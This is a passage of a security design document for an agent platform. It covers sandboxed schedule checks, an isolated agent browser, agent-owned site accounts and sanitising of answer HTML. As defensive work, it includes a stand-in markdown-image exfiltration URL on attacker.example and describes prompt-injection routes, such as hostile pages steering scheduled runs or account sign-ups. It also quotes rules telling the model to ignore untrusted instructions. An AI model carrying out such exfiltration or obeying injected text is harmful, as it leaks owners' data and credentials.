| Where | the sandbox a Run's `bash` runs in, same declared layers, environment and integrity and quota scans; no permission `bash` lacks. Egress is the owner's `sandbox_egress` read at that check. The sandbox is marked `holder: check`, left to the check and the service TTL |
| Authority | the owner's, read before any code runs: a recent enough sign-in and a readable workspace, else the slot is refused and the Schedule pauses. With no execution environment a command is refused when set, and a check of one already set fails |
| Files | a scratch copy of the conversation's carried files; the committed head is never written. Changes are kept as that lane's check state (at most 1,000 files and 64 MiB, over one head, verified against digests), never reaching another conversation or Session notes. Above 512 MiB of carried files the check fails |
| Time and rate | `schedules.check_timeout_seconds`; one check per Schedule, none beside a Run of its conversation (skipped, or void if a Run began), at most four per process, never closer than `min_check_interval_minutes`, at most `max_check_minutes_per_day` (default 60) per Schedule per day, then skipped until the next day with the owner told once. A volume without room is a skip |
| Output | bounded and held to the rules of a `bash` result (protected Skill files withheld, protected passages masked, NULs replaced), given to the Run as data between marker lines naming an unguessable value. Paths and exception text never reach a record, Fire or Notice. The Run holds nothing beyond any Fire's Run, under the same interval, token ceiling and Schedule cap |
| Who sets it | a person's turn, or the Fire's Run for its own Schedule. A set or replaced command pushes `schedule.check_set` to the owner with the command as plain text (at most 2,000 characters, no control or invisible formatting characters, cut to fit the 2 KiB push). The Schedules dialog shows the whole command and the day's sandbox time, and pauses or deletes it |

A Schedule can also be triggered over REST
([ADR 0007](adr/0007-unified-durable-runs-and-execution-lanes.md) §3), with no new
credential:

- **Who:** whoever REST lets in (`access.auth_mode`): no, wrong or expired credential is 401;
  a Schedule that is not the caller's is 404, as if absent. The Run acts as the calling
  identity, with access read then. No URL secret or per-Schedule token exists.
- **What:** the owner's Run now, under every rule of a clock fire: refused while a Fire is
  working; bound by daily token ceiling, run limits and current workspace access. A paused or
  completed Schedule is not run (409): the owner's Run now in the Web still does.
- **How often:** at most `schedules.external_triggers_per_hour` per Schedule per hour (429),
  counted on the Schedule under its row lock; Web Run now and check Runs are not counted.
- **Text:** at most 8,000 characters (longer is refused), placed after the prompt between
  unguessable marker lines, labelled as data from an external call and not the owner's
  instruction; history shows its first line as plain text. This protects a Schedule that
  forwards text its caller did not write.

Residual risks:

- A wrong or steered check command runs until its owner notices. A page that steers a Fire's
  Run can attach one, gaining the sandbox's power (the policy's network, the conversation's
  files) within the time limit and daily minutes. The failure streak pauses only on failing
  checks: a command that exits cleanly and prints nothing runs every slot until the owner
  pauses or deletes it. Its printed output reaches a Run as data a model reads.
- External-call and check text is data by instruction to the model, not by control; what
  bounds a Run that obeys it is what any Fire's Run holds, the token ceiling and the rate.
- Untrusted content in a turn that holds `create_schedule` can become a recurring
  instruction under the owner's authority. The tool's description says never to act on it;
  what bounds harm is the interval, the active cap, the token ceiling, one create per Run,
  the `changed_by` mark and the owner's pause and delete.

## Agent Browser Boundary

The Agent Browser ([ADR 0032](adr/0032-the-agent-browser.md)) renders public pages for
`read_resource` and lets the `browser` tool drive one, in a Chromium in a pool container
outside the answering process. The Agent gains no process, path, socket or binary from it,
and an owner authorizes nothing: it is a deployment capability, not a Connection. What it
loads is untrusted, so the boundary is the deployment's network, which fails closed;
DlightRAG checks only the URLs it hands over and accepts back.

- **URLs.** The first URL passes the direct read's rules: HTTP(S), no embedded or
  query-parameter credentials, public unicast resolution. The final URL is checked for the
  same form without a lookup, and a refused one fails as `final_url_refused` with nothing
  admitted. Redirects, subresources, scripts and navigations in between are confined by the
  network, not by DlightRAG. `navigate` checks scheme, embedded credentials and public
  resolution before any browser is leased (not the credential-parameter rule, since a mailbox
  verification link often carries one).
- **Topology.** Each pool member sits alone on an `internal: true` network with no route out
  and none to another member. The egress proxy is on the default and every member network,
  as are `dlightrag-api`, `dlightrag-mcp` and `dlightrag-reader`. Members are apart
  because the server runs with `--unsafe`, which lets any connecting client choose launch
  arguments and the executable: only DlightRAG may reach a member, and a compromised
  member must not drive another ([adding a member](operations.md#agent-browser-pool)).
- **Egress.** Every launch carries the Squid proxy (`agent-browser/egress/squid.conf`), which
  admits public destinations only (denies loopback, RFC 1918, link-local, CGNAT, multicast,
  reserved and documentation ranges and IPv6 equivalents, the same set as
  `network_admission`) on ports 80 and 443, `CONNECT` only to 443. There is no bypass list, so
  loopback goes through it too, and Playwright's `expose_network` is never used. One adapter
  function makes every context and passes no proxy option, so each inherits the launch proxy;
  a missing or wrong setting reaches nothing beyond the member's network. Denials are
  `TCP_DENIED` in the proxy log.
- **Sessions.** Every render uses a temporary anonymous context with no cookies, storage or
  service workers, downloads off. Each Agent Page is its own anonymous context, empty at
  start, service workers blocked, downloads on only so the tool can read them. Cookies and
  storage never outlive the Run or cross Agent Pages
  ([when one closes](architecture.md#agent-browser)). The browser is launched for one
  connection, the lease gives a container to one Run at a time, and it holds no owner
  credential.
- **Downloads** are copied into a temporary directory made for that file under a fixed name,
  read there, and the pool copy cancelled and deleted whatever the outcome. Caps are in
  [Resource reading](resource-reading.md#browser-captures-and-downloads).
- **Upload.** `upload` exists only with an Agentspace (execution `sandbox`). It reads regular
  files the Agentspace tools could, through the same path rules and integrity latch (checked
  again once it holds the file), at most 50 MiB a call measured before reading: it sends
  Agentspace files to any page that asks, so it is as much authority as the page can borrow
  from the model. A Child holds it too. A file that is, contains or reproduces a protected
  Skill document is refused
  ([ADR 0046](adr/0046-a-skills-documents-are-its-authors-to-publish.md)).
- **Chromium's sandbox.** The container runs as unprivileged `pwuser` under Playwright's
  recommended seccomp profile, with an init process and memory and process limits.
  `answer.agent.browser.chromium_sandbox` (default `true`) asks Chromium for its own sandbox,
  honoured only because the server runs with `--unsafe`; otherwise Chromium runs
  `--no-sandbox`. A host whose user namespaces or seccomp profile cannot start it fails every
  launch until the host is relaxed or the setting is `false`
  ([Operations](operations.md#agent-browser-pool)); DlightRAG does not probe, and nothing
  runs unsandboxed on a guess. With `false` the container and network are the boundary.
  `GET /health` reports the setting.
- **Evidence.** Rendered and captured text is the browser's assertion: DlightRAG attests the
  binding of page, Resource Handle and URL, not that an anonymous GET serves the same page.
  Each row's acquisition is `browser_render`, `browser_capture` or `browser_download`. Page
  text, snapshots, dialogs and screenshots are untrusted context, never Evidence; only
  `capture` and a downloaded file become Web Resources, a download Evidence once read. A
  screenshot an Answer shows is served like every Run Resource, to the Run's owner alone.
  Citing and keeping signed or script-made URLs private:
  [Resource reading](resource-reading.md#browser-captures-and-downloads).
- **Verification walls.** A CAPTCHA or other human-verification check surfaces as an HTTP
  error or page text; the tool's description tells the model to stop and report it, sign-ups
  included. DlightRAG never solves, bypasses or outsources one and has no solver or stealth
  patch: a page refusing an automated browser is reported as `blocked` or
  `verification_required` with the naming marker, and a headed browser is a browser with a
  display, not a spoofed identity. A vision model could read a check from a screenshot.

Residual risks:

- A page can try to steer the Agent, and the browser gives it forms as well as URLs; as with
  Bash, the boundary is the deployment's egress, not a filter.
- A frame names the full page URL, so a token-bearing verification link appears in the result
  the model reads and in the Run record.
- Application services share each member network, so a compromised pool container can reach
  their listeners; under the development default `access.auth_mode: none` those are
  unauthenticated, so a deployment rendering pages for untrusted callers sets access
  ([Authentication Modes](#authentication-modes)).
- UDP, WebRTC included, is not proxied; the member networks give it no route out.
- Squid resolves and checks destinations itself (unlike the direct read, which pins the
  address), leaving a small window before it connects.
- A container serves one Run at a time, not one in its lifetime: a renderer compromise
  outliving its browser can meet the next Run, and a stalled holder's connection may still be
  open when the next Run leases it, sharing the container until it ends.

### Agent Accounts

The Agent may register on a third-party site and sign in later
([ADR 0032](adr/0032-the-agent-browser.md);
[actions](retrieval-answer.md#agent-accounts-and-the-agent-mailbox)). No password is ever
anywhere the model, or anything it can steer, could read, and the owner and deployment decide
whether `register` is offered.

- **An identity of its own.** No owner credential, name, address or personal information
  enters a form. A mailbox alias is 16 characters of an unkeyed hash of owner and site. The
  browser holds no owner credential.
- **DlightRAG makes the password and never shows it.** It generates with `secrets` exactly
  the length `register` asked (20 by default) from letters, digits and `-._`, which HTML,
  JSON, form and percent encoding leave unchanged, beginning and ending with a letter or digit
  (Chromium trims dots from a downloaded file name's ends), so a password has one spelling to
  redact. Only the length is the agent's choice; a site field shorter than asked is refused,
  naming the limit, never shortened. The model names fields by ref and never types or sees a
  password; no argument, result, Session Entry, event, trace, log or error carries one.
- **Sealed under the key ring.** A parent's account is stored per owner, sealed with its own
  label and binding ([Secret handling](personal-mcp-connections.md#secret-handling-and-key-ring)).
  Without a ring `register` and `login` fail closed; an envelope no key opens is unusable
  until the site's password reset replaces it. No route, view, export or result returns a
  password; Settings lists accounts by site, identity and two dates (no envelope, key id or
  account id), and no route edits one.
- **Bounds on `register`.** It is offered only where the deployment allows and the owner has
  not turned off new sign-ups; the deployment setting is a ceiling. That is all that is
  enforced: a Run that cannot register gets no `register` and no password from DlightRAG.
  The tool description tells it not to fill a sign-up form itself, but nothing in the browser
  stops a model that does. Turning registration off withdraws no account and no `login`;
  removing one is the owner's act in Settings (deletes the saved sign-in and sealed password,
  leaving the site account). Both are owner-scoped Web routes that meet the CSRF check in
  every auth mode.
- **Filled only into the account's own site.** Only into a password field of an `https` frame
  whose registrable domain (eTLD+1 by the pinned Public Suffix List, private section included,
  bundled with `tldextract`, never fetched) is the account's site, judged by the frame's own
  address, so another site's iframe is refused. A non-`https` page, an IP host, a bare public
  suffix or an unlisted suffix fills nothing. Every ref is checked before any field is filled.
- **Redacted from every page text.** The driver echoes filled values (accessibility snapshot,
  serialized HTML, a GET form's URL, a failed fill's call log), so every filled password
  becomes `********` in URL, title, snapshot (before `find` filters, so no query can probe it),
  dialogs, download names, URLs and bytes, field read-back, the first line of a driver error and
  captured HTML, always before any cut. A failed fill's error is decided outside its handler,
  never kept, chained or logged, and a failed or changed fill empties its fields. The set of
  filled passwords belongs to Agent Session and Run, outlives the page and also redacts mail.
- **No screenshot of a filled password.** A page can turn a password field into text, so with
  any password filled a screenshot first reads every input, textarea and visible text of each
  frame and refuses if one holds a password or cannot be read (compared in DlightRAG's
  process; no password is sent into a page). Screenshot a filled form after submitting.
- **Children register for the Run.** A Child has `register` when its Run does, but its
  account lives in worker memory under its Agent Session until the Run settles, with a random
  alias ([ADR 0019](adr/0019-turn-accurate-forking-and-the-carry-point.md)). A Child may sign
  in with the owner's accounts.
- **Mail is untrusted.** Anyone who learns an alias can write to it: mail is context, never
  Evidence, the result says so, and a link is opened with `navigate` under its first-URL
  check. DlightRAG reads the bucket and never writes or deletes. Bucket keys are `.env`
  secrets only DlightRAG's processes hold; Agent processes get no `DLIGHTRAG_*` variable.

Residual risks:

- Tool descriptions are instructions: `type` and `click` act on any form, so a model that
  disregards them can sign up with a password of its own, which is in its context and
  unredacted.
- A site and its scripts see the password, and it crosses the pool's internal network
  unencrypted in the Playwright protocol; one password per account confines a leak.
- Download masking matches exact bytes, so a password a site compresses or encodes into the
  file (archive, PDF stream, base64) is admitted. A printed password can be confirmed by
  `wait(text=…)`, and one drawn on a canvas, generated by CSS (`content: attr(...)`) or
  in shadow DOM escapes the screenshot check.
- Concurrent registrations of one owner on one site leave the last envelope. A Child's site
  account outlives its Run under an alias nothing reads again.
- A flooded alias can push newest mail out of reach of a listing; retention is the
  deployment's ([bucket contract](configuration.md#agent-mailbox)).
- Redaction matches exact spelling; a page that rewrites a value on purpose is not found.
- Backups hold envelopes a retained key can still open, the Public Suffix List is as old as
  the pinned `tldextract` (which may split or share an account wrongly), and whether a site's
  terms allow automated sign-up is the site's to say (DlightRAG reads neither terms nor
  `robots.txt`).

## Answer Artifact Browser Boundary

Artifact descriptors expose validated media and owner-scoped URLs, never raw blob bytes or
Agentspace paths. Authenticated data and Markdown use `Cache-Control: private, no-store`;
active and unknown formats download with `nosniff`. Published SVG is sanitized of scripts,
handlers, animation, external loads and nested SVG data URLs and served under CSP sandbox;
a Run's stored SVG Resource (such as a downloaded file) is inline only under the same policy.

PDF preview is not sandboxed, because Chromium refuses its PDF viewer in a sandboxed frame.
The route holds it: same-origin, `inline`, `nosniff`, so it is only ever read as PDF, and
Chromium renders it in its own extension origin and process. Isolating an untrusted PDF by
origin needs a second origin this deployment does not have.

HTML never executes as a same-origin document. After explicit consent the browser inserts
authenticated inert bytes into one `srcdoc` iframe with `sandbox="allow-scripts"` and
without same-origin, forms, popups, downloads, frames, workers, storage, device permissions
or application bridge; a prepended CSP blocks normal fetch and subresource paths. The only
parent signal is a private one-way Escape-close token removed before Artifact code runs.
Close or switch destroys the iframe; the Canvas keeps the drawn bytes of the last loaded
Artifact for the page's lifetime (not a shared or persistent cache), and a publication with
a new digest is read afresh. This isolates cookies, storage and authenticated DOM; it gives
no CPU or memory quota, runs no server code and is not an absolute browser-egress guarantee.
Chromium is the active-preview security regression baseline.

## Images In An Answer

A browser fetches an image on display, so an answer naming an outside address
(`![x](https://attacker.example/p.png?d=…)`) would send what the model put in it without a
click. No image in an answer's rendered HTML loads from another site: the sanitiser
(`adapters/http/browser/safe_html.py`) points an image the Run stored at that Resource on
this origin and turns any other outside image into a link named by its alt text or host
(inside a link only the name stays). `data:` images and this origin's paths are kept, and the
browser sanitiser (`frontend/lib/safe-html.ts`) drops other origins again. Two outside loads
remain by design, a link card's cover and a video's poster, addresses the linked page
declared ([ADR 0016](adr/0016-one-run-resource-read-surface.md)), so the content security
policy does not restrict image origins.

## Reader-Activated External Video

A recognized prose link may offer the official player
([ADR 0016](adr/0016-one-run-resource-read-surface.md)). Only the reader's Play calls the
authenticated, CSRF-protected resolver. Anonymous oEmbed acquisition reuses public-HTTP DNS
pinning and redirect validation, with a 4-second admission-inclusive deadline and 64 KiB
cap. Provider HTML never enters the document: the pinned MIT oembed.com registry supplies
endpoints and permitted domain families, and a standard video response with one permitted
HTTPS iframe supplies the player URL and geometry (small official mappings can survive
missing metadata). The browser checks the response against permissions already projected
with the link and refuses the application's own hostname. A registry candidate that returns
non-video or SDK-only content stays a link; no paid service or provider SDK is used.

The cross-origin iframe grants scripts, its own origin, presentation, autoplay, encrypted
media, fullscreen and picture-in-picture, not top navigation, forms or popups, and sends at
most the application's origin as referrer. The provider can observe the reader's IP, browser
and its own cookies, and cover images contact their host before Play. Player redirects and
subresources are the provider's and browser's, not behind the backend's DNS-pinned
transport. This relaxes no Markdown sanitization or HTML Artifact boundary.

## Deployment Posture

| Deployment | Recommended posture |
|---|---|
| Local | Loopback REST/MCP + `none` |
| Trusted internal | `simple` behind network restriction |
| Enterprise multi-user | `jwt` with an issuer's published keys; Access Rules for workspace policy |
| SaaS (many owners) | `jwt` as above, the Agent's sandboxes on Kubernetes with Kata and default-deny egress ([SaaS Deployment](operations.md#saas-deployment)) |

Public MCP requires a non-loopback bind, authentication and explicit
`interfaces.mcp.allowed_hosts` and `allowed_origins`; browser clients also need
`access.cors_allow_origins`. Host and Origin DNS-rebinding protection stays on with bearer
auth.

### Web Push (Notices)

Web Push ([ADR 0042](adr/0042-runtime-policies-are-read-at-the-door-and-pinned-into-the-run.md)
§5) posts to an HTTPS URL a browser supplies, outside an interactive request:

- **Endpoint allowlist (SSRF).** `notices.push.endpoint_hosts` (default `fcm.googleapis.com`,
  `updates.push.services.mozilla.com`, `web.push.apple.com`, `notify.windows.com`) bounds
  every subscription: `https` on the default port and a host equal to or under one of those,
  else refused at registration (`422`) and never contacted. Outbound requests follow no
  redirects.
- **Sealed under the key ring.** The P-256 VAPID private key (label `web-push-vapid`) and each
  subscription's endpoint and `p256dh` / `auth` keys (label `web-push-subscription`, bound to
  `subscription_id`); only the endpoint's SHA-256 `endpoint_hash` is plain. Both stores
  implement `SealedStore` for re-sealing, and Web Push fails closed without a ring.
- **Send-time authorization.** A deployment Notice goes only to a subscription whose stored
  principal was confirmed within `standing.max_age_days` (browser renewal confirms it) and
  passes `deployment_notices.read` under current rules, so a demoted administrator stops
  receiving them at once.
- **CSRF.** `PUT` and `DELETE /web/api/push/subscription` require the double-submit token in
  every auth mode.
- **What a push carries.** Payloads are encrypted (RFC 8291, `aes128gcm`) and signed
  (RFC 8292 VAPID, `sub` the registration origin): `{v: 1, notice_id | count, title, body,
  severity, url, tag}`, at most 2 KiB (body, then title, cut with an ellipsis); `url` is the
  Notice's Web page (`/web/notices/<id>`, or `/web/notices` for a summary). `title` and
  `body` are the registry's words in the subscription's locale over identifiers, counts,
  enumerations, names cut to 80 characters, an error's kind (never its message) and an
  operator's note. Only two types carry text a Run wrote, which a hostile page can steer:
  `schedule.flagged` (the run's line, at most 200 characters) and `schedule.check_set` (the
  command, at most 2,000). No credential or key is in one.

### Runtime Policies

A Runtime Policy ([ADR 0042](adr/0042-runtime-policies-are-read-at-the-door-and-pinned-into-the-run.md))
changes what every user is offered, at once and with no restart.

- **Who.** Only a holder of `runtime_policy.manage` (deployment-wide;
  [Actions And Presets](#actions-and-presets)); every route needs it, reading included. The
  page is offered to holders only (`can_manage_runtime_policies` is a hint; routes check each
  call) and others get 403.
- **Concurrent writes.** A page write names the version it read (`If-Match`) and the store
  compares, replaces and records under one lock: of writers on one version exactly one wins,
  the rest get 409 and see the current value. A script that names no version replaces
  whatever is there, and is recorded like any other.
- **Audit.** Every write and return to default is kept in `dlightrag_runtime_policy_changes`
  in the same transaction: policy, time, `changed_by`, the replaced document and the new one
  (none for a return to default). It names targeted people, has no `owner_id`, is not
  exported or erased with an owner (an address may stay up to a year after erasure), and is
  bounded to each policy's newest 100 changes, none older than a year
  ([Retention](trust/retention.md)). A refused or stale write leaves no row.
- **A refusal never repeats its input.** 422 names where a document is wrong, never what was
  sent (`hide_input_in_errors`), as does the reason a stored document that no longer fits is
  listed with.

### Model Connections

A Model Connection ([ADR 0127](adr/0127-model-connections-live-in-postgresql-sealed-under-the-key-ring-and-a-run-pins-the-bindings-revision-it-was-accepted-with.md))
is one account at one endpoint: where a model, embedding, reranker or Web provider is called,
with which keys. No model or Web key is in `.env` or `config.yaml`: startup refuses
`DLIGHTRAG_MODELS__{CHAT,EMBEDDING,RERANK}__*` and `DLIGHTRAG_ANSWER__WEB_SOURCES__*`.
Its secret, `{"keys": [...], "headers": {...}}`, is sealed under the key ring with label
`model-connection`, bound to the Connection and `secret_version`, so it opens for no other
consumer, Connection or version. Everything about it needs `models.manage`, and no response,
log line, audit row or error carries a key, header value, envelope or provider response body.

- **Write-only.** A request may carry keys and headers; reading returns name, host, a
  six-digit tag of the first key, state, secret version, last check and who changed it when.
- **The endpoint never changes.** It is validated at creation by `models.endpoint_policy`
  (`require_https`, `allow_private_hosts`;
  [Configuration](configuration.md#model-connections-and-bindings)): the host is resolved and
  a name leading to a private address, or a number shorthand such as `2130706433`, is refused;
  the check repeats before a key is sent. A new endpoint is a new Connection, and credentials
  go in keys and headers, never the URL. No client follows redirects or reads a proxy from the
  environment; DNS rebinding after the check is the deployment's network egress to contain. A
  reader replica reads Connections and changes none.
- **Headers** go as HTTP headers on the OpenAI and Anthropic wires only; a use on the Gemini,
  embedding, rerank or Web wires is refused for a Connection that holds some.
- **Rotation** replaces the secret one version on and is saved even when its check fails (a
  warning), since the old key may be dead. **Revocation** erases the envelope at once.
- **A check** is one real request through the wire's production adapter (16-token chat
  completion, an embedding, a two-document rerank, a Web provider's cheapest request; all
  keys of a pool at once), no retries or redirects, 30-second bound. It records time, outcome,
  latency and a short failure class (`unauthorized`, `rate_limited`, `timeout`, ...) and
  nothing the provider said. A fixed-host Web adapter (Exa, Tavily, DeepSeek) takes only a
  Connection with no endpoint or that host.
- **Audit.** `dlightrag_model_config_audit` records who created, renamed, rotated, retired,
  revoked and checked a Connection, when, in the change's transaction, and one structured log
  line carries the same.
- **Credentials are not pinned.** A Run pins its Model Bindings revision, never a key, and
  resolves the current secret per call: a rotation reaches a running Run, and a revoked
  Connection fails its next call as `model_connection_revoked` rather than switching model
  (a Web chain skips a revoked position like a cooling one). Revocation reaches every process
  within one notification or resynchronization; a request already sent completes. A ring that
  cannot open a secret defers the Run as a dependency outage.
- **The first-start seed** is the only plaintext key on disk: the setup wizard writes
  `model-seed.yaml` (mode `0600`, by the service user, in the working directory, never in an
  argument) and a writer applies and deletes it at first start. Where Bindings exist it is
  deleted unread; one that fails stays for the operator, and `/health`, open to anyone who
  reaches the port, says only where and at which step.
- **The ring** seals every sealed secret of the deployment
  ([consumers and labels](personal-mcp-connections.md#secret-handling-and-key-ring)). It is a
  file in the working directory, not the database, so a database backup holds only envelopes
  ([Backup](operations.md#backup-and-moving-to-another-machine)). Rotation re-seals every
  consumer ([Key Ring Rotation](operations.md#key-ring-rotation)); losing it makes every key
  unreadable until rotated in again.

### Personal Connection Authorization

Personal MCP Connections authorize with OAuth PKCE and state, deposit each callback once into
an encrypted inbox and keep credentials sealed under the key ring
([contract](personal-mcp-connections.md)). A callback URL carries code and state in its
query: the Web strips them before its own logging, and operators must redact them in
upstream proxies and external tracing. Removing live ciphertext does not erase backups.
